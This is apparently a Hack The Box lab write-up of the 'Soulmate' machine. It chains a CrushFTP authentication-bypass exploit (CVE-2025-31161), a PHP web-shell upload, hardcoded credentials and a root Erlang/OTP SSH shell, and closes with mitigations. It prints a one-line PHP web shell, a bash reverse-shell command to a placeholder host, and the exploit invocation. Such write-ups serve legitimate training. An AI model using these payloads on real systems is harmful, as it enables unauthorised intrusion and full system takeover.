# HTB — Soulmate

| Property | Details |
|---|---|
| Operating System | Linux |
| Difficulty | Easy |
| Role | Web → user → root |
| Platform | Hack The Box |

**Skills demonstrated:** Virtual-host discovery, CrushFTP authentication-bypass exploitation, web-shell upload via VFS, credential hunting, and abuse of an over-privileged Erlang/OTP SSH service.

---

## Table of Contents

- [Overview](#overview)
- [Attack Chain](#attack-chain)
- [1. Enumeration](#1-enumeration)
- [2. Foothold — CVE-2025-31161 (CrushFTP Authentication Bypass)](#2-foothold--cve-2025-31161-crushftp-authentication-bypass)
- [3. Web Shell — www-data](#3-web-shell--www-data)
- [4. User — Hardcoded Credentials](#4-user--hardcoded-credentials)
- [5. Root — Erlang/OTP SSH on localhost:2222](#5-root--erlangotp-ssh-on-localhost2222)
- [Root Cause and Mitigations](#root-cause-and-mitigations)
- [Key Lessons](#key-lessons)
- [References](#references)

---

## Overview

Soulmate runs a PHP dating site on `soulmate.htb` and a CrushFTP instance on the `ftp.soulmate.htb` virtual host (HTTP, port 80).

CrushFTP is vulnerable to the **CVE-2025-31161 authentication bypass**, which allows an attacker to create an admin account. Through the admin VFS, a PHP web shell can be written into the share that backs the main site's web root, providing code execution as `www-data`.

An Erlang startup script on disk contains hardcoded credentials for the user `ben`. The account can reach an Erlang/OTP SSH daemon bound to `localhost:2222` that runs as root. Its Erlang shell exposes `os:cmd/1`, which executes commands as root.

## Attack Chain

| Stage | Technique | Result |
|---|---|---|
| Foothold | CVE-2025-31161 on CrushFTP → create admin → PHP web shell | `www-data` |
| User | Recover hardcoded `ben` credentials from an Erlang startup script | Access as `ben` |
| Root | `ben` → Erlang/OTP SSH on `localhost:2222` → `os:cmd/1` | Root command execution |

---

## 1. Enumeration

### Port scanning and host configuration

```bash
nmap -sC -sV -A -oN nmap/initial 10.10.11.X

echo "10.10.11.X soulmate.htb ftp.soulmate.htb" | sudo tee -a /etc/hosts
```

Discovered services:

| Port | Service |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |

### Virtual-host discovery

```bash
ffuf -u http://10.10.11.X -H "Host: FUZZ.soulmate.htb" \\
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
# ftp.soulmate.htb -> CrushFTP web interface (v11.x)
```

`soulmate.htb` is a PHP dating app with little attack surface. The `ftp.soulmate.htb` virtual host serves the CrushFTP interface over **HTTP on port 80**.

> **Protocol note:** This is not the FTP protocol. Connecting with an FTP client returns `421`/`530` because of a protocol mismatch, not necessarily because authentication failed. Use a browser or HTTP tooling instead.

---

## 2. Foothold — CVE-2025-31161 (CrushFTP Authentication Bypass)

As of **2026-11-22**, according to Outpost24 and NVD, **CVE-2025-31161** is a critical authentication bypass (CVSS 9.8) in CrushFTP's HTTP component. It affects the handling of the `AWS4-HMAC-SHA256` authorization header and impacts CrushFTP versions `10.0.0`–`10.8.3` and `11.0.0`–`11.3.0`.

The bypass allows an unauthenticated attacker to act as an existing account (for example, `crushadmin`) and create a new admin user.

The original draft also noted the earlier rejected identifier **CVE-2025-2825**. This was briefly circulated after a disclosure mix-up; the vulnerability is now tracked as **CVE-2025-31161**. Use CVE-2025-31161 when citing the issue.

Run the exploit:

```bash
python3 cve-2025-31161.py \\
  --target_host ftp.soulmate.htb --port 80 \\
  --target_user crushadmin \\
  --new_user hacker --password <password>
```

Log into the CrushFTP web interface using the newly created admin account.

---

## 3. Web Shell — www-data

CrushFTP's admin interface maps shares through its Virtual File System (VFS). Grant the new user write access to the share that backs the main site's document root (in this case, `/webProd/`, served by the `soulmate.htb` virtual host), then upload a PHP shell into that share.

```bash
# Upload shell.php into the web-root-backed share, then:
curl "http://soulmate.htb/shell.php"
```

The request executes the uploaded PHP as `www-data`.

Writing into the CrushFTP-managed share turns file access into code execution on the PHP site because the share and the web root are the same directory.

A minimal shell is easier to debug than the reverse-shell loop:

```php
<?php system($_GET['c']); ?>
```

Then upgrade to an interactive reverse shell:

```bash
bash -i >& /dev/tcp/<ip>/<port> 0>&1
```

Stabilize the shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 4. User — Hardcoded Credentials

Inspect the Erlang startup script:

```bash
cat /usr/local/lib/erlang_login/start.escript
# ... hardcoded credentials for user 'ben' ...
```

Switch to `ben` using the recovered credentials, or connect over SSH:

```bash
su ben
# or:
ssh ben@10.10.11.X

cat ~/user.txt
```

---

## 5. Root — Erlang/OTP SSH on localhost:2222

A root-owned Erlang/OTP SSH daemon listens on `127.0.0.1:2222`. As `ben`, connect to it:

```bash
ssh ben@localhost -p 2222
```

This opens an Erlang shell. Because the daemon runs as root, `os:cmd/1` executes commands with root privileges:

```erlang
1> os:cmd("id").
"uid=0(root) gid=0(root) groups=0(root)\n"

2> os:cmd("cat /root/root.txt").
```

### Unauthenticated alternative — CVE-2025-32433

An unauthenticated alternative is **CVE-2025-32433**, a critical pre-authentication RCE (CVSS 10.0) in the Erlang/OTP SSH server. It was fixed in OTP-27.3.3, OTP-26.2.5.11, and OTP-25.3.2.20, and can reach the same daemon without credentials.

The authenticated `os:cmd/1` path described above is simpler once the `ben` credentials are known.

---

## Root Cause and Mitigations

| Layer | Issue | Recommended mitigation |
|---|---|---|
| CrushFTP | Authentication bypass, CVE-2025-31161 | Upgrade to a patched CrushFTP version (≥ 11.3.1); restrict exposure of the admin interface. |
| Web root | Upload share mapped to a PHP-executing web root | Do not map writable file shares into a directory served as executable code; disable PHP execution in upload paths. |
| Credentials | Hardcoded `ben` credentials in an on-disk Erlang script | Remove secrets from scripts; use a secrets store; rotate exposed credentials. |
| Erlang SSH | Management daemon runs as root and exposes a full `os:cmd` shell | Run the service unprivileged; disable the interactive shell or restrict `os:cmd`; patch CVE-2025-32433. |

## Key Lessons

- An HTTP port serving a file-transfer product is not necessarily an FTP service. Responses such as `421`/`530` can indicate a protocol mismatch rather than an authentication problem.
- A writable share that overlaps the web root converts file access into code execution.
- A management daemon (here, Erlang/OTP SSH) running as root is a direct privilege-escalation path if it exposes a command primitive such as `os:cmd/1`.

## References

- Outpost24 — CrushFTP authentication bypass (CVE-2025-31161)
- NVD — CVE-2025-31161
- Erlang/OTP advisory — CVE-2025-32433 (GHSA-37cp-fgq5-7wc2)
- NVD — CVE-2025-32433

---

*Performed against a Hack The Box machine for educational purposes.*
